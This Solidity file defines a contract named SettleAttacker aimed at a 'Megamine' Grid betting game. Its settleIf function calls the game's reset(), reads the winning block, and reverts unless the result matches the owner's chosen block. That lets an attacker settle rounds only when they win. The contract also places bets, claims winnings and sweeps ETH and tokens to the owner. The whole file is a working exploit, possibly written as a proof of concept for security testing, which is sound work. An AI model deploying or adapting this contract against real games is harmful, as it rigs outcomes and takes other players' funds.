// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IGrid {
    function reset() external;
    function deploy(uint8[] calldata blockIds) external payable;
    function claimETH() external;
    function claimBEAN() external;
    function currentRoundId() external view returns (uint64);
    function getRound(uint64 roundId) external view returns (
        uint256 startTime, uint256 endTime, uint256 totalDeployed, uint256 totalWinnings,
        uint8 winningBlock, address topMiner, uint256 topMinerReward, uint256 beanpotAmount, bool settled
    );
    function MIN_DEPLOY() external view returns (uint256);
}

/// @notice Helper that conditionally settles a Megamine round only if reset() produces
///         the requested winningBlock. An unfavorable call reverts atomically, restoring
///         Grid and round state so the round remains open for the next block.
contract SettleAttacker {
    IGrid public immutable grid;
    address public immutable owner;
    uint64 public settledRound;
    uint8 public settledBlock;

    constructor(IGrid g) payable {
        grid = g;
        owner = msg.sender;
    }

    receive() external payable {}

    modifier onlyOwner() {
        require(msg.sender == owner, "owner only");
        _;
    }

    function deploy(uint8[] calldata blockIds) external payable {
        require(msg.sender == owner, "owner only");
        grid.deploy{value: msg.value}(blockIds);
    }

    function settleIf(uint64 roundId, uint8 wantedBlock) external {
        grid.reset();
        (,,,, uint8 wb,,,, bool settled) = grid.getRound(roundId);
        require(settled && wb == wantedBlock, "unfavorable winning block");
        settledRound = roundId;
        settledBlock = wb;
    }

    function claimETH() external {
        grid.claimETH();
    }

    function claimBEAN() external {
        grid.claimBEAN();
    }

    function withdraw() external onlyOwner {
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "eth send failed");
    }

    function sweepToken(address token) external onlyOwner {
        (bool ok, bytes memory d) = token.call(abi.encodeWithSignature("transfer(address,uint256)", owner, _bal(token)));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "token send failed");
    }

    function _bal(address token) internal view returns (uint256 b) {
        (bool ok, bytes memory d) = token.staticcall(abi.encodeWithSignature("balanceOf(address)", address(this)));
        require(ok && d.length >= 32, "balanceOf failed");
        b = abi.decode(d, (uint256));
    }
}
